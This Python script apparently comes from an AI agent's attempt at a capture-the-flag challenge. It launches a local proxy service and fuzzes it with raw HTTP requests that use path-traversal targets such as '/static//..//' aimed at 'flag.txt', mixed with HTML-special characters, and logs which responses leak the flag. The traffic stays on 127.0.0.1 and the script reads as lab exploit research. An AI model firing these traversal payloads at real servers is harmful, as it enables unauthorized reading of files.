#!/usr/bin/env python3
from __future__ import annotations

import os
import re
import socket
import subprocess
import time
from pathlib import Path


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
ATT = ROOT / "solve" / "attempt-codex-03"
OUT = ATT / "raw_redirect_outputs"
LOG = ATT / "raw_redirect_bytes.log"


def recv_all(port: int, payload: bytes, timeout: float = 2.0) -> bytes:
    data = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(payload)
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                data.extend(chunk)
        except socket.timeout:
            pass
    return bytes(data)


def req(target: bytes) -> bytes:
    return b"GET " + target + b" HTTP/1.1\r\nHost: edge.local\r\nAccept: text/html\r\nConnection: close\r\n\r\n"


def status(resp: bytes) -> str:
    return resp.split(b"\r\n", 1)[0].decode("latin1", "replace")


def loc(resp: bytes) -> str:
    m = re.search(br"\r\nLocation:\s*([^\r\n]+)", resp, re.I)
    return m.group(1).decode("latin1", "replace") if m else ""


def body_snip(resp: bytes) -> str:
    b = resp.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in resp else resp
    return b[:240].decode("latin1", "replace").replace("\n", "\\n")


def main() -> int:
    OUT.mkdir(parents=True, exist_ok=True)
    atoms = [b"&", b'"', b"<", b">", b"'"]
    targets: list[bytes] = []
    for n in range(1, 7):
        raw = b"".join(atoms[:n % len(atoms)] or [b"&"])
        targets.append(b"/static//..//" + raw + b"//flag.txt")
        targets.append(b"/static//..//" + raw * n + b"//status")
        targets.append(b"/static//..//" + b"A" * 8 + raw * n + b"B" * 8 + b"//flag.txt")
    targets += [
        b"/static//..//%22%3c%3e//flag.txt",
        b"/static//..//\"<>//flag.txt",
        b"/static//..//%26\"<>//flag.txt",
        b"/static//..//&\"<>//flag.txt",
    ]
    lines = []
    for i, target in enumerate(targets):
        env = os.environ.copy()
        env.setdefault("P1GROXY_LISTEN_PORT", "18080")
        env.setdefault("P1GROXY_UPSTREAM_PORT", "15081")
        proc = subprocess.Popen(
            ["./deploy/run-local.sh"],
            cwd=SRC,
            env=env,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
        )
        try:
            time.sleep(1.25)
            payload = req(target)
            try:
                direct = recv_all(15081, payload)
            except Exception as e:
                direct = f"ERROR direct {type(e).__name__}: {e}".encode()
            try:
                proxy = recv_all(18080, payload)
            except Exception as e:
                proxy = f"ERROR proxy {type(e).__name__}: {e}".encode()
            (OUT / f"{i:03d}_direct.bin").write_bytes(direct)
            (OUT / f"{i:03d}_proxy.bin").write_bytes(proxy)
            danger_direct = any(x in direct for x in [b'"<>', b'&quot;', b'&lt;', b'&gt;', b'&amp;'])
            danger_proxy = any(x in proxy for x in [b'"<>', b'&quot;', b'&lt;', b'&gt;', b'&amp;', b"r3ctf", b"R3CTF", b"FLAG"])
            time.sleep(0.1)
            rc = proc.poll()
            lines.append(
                f"{i:03d} rc={rc} direct={status(direct)!r} proxy={status(proxy)!r} "
                f"danger_direct={danger_direct} danger_proxy={danger_proxy} "
                f"loc_direct={loc(direct)!r} loc_proxy={loc(proxy)!r} "
                f"target={target!r} body_proxy={body_snip(proxy)!r}"
            )
        finally:
            proc.terminate()
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.kill()
    LOG.write_text("\n".join(lines) + "\n")
    print(LOG.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
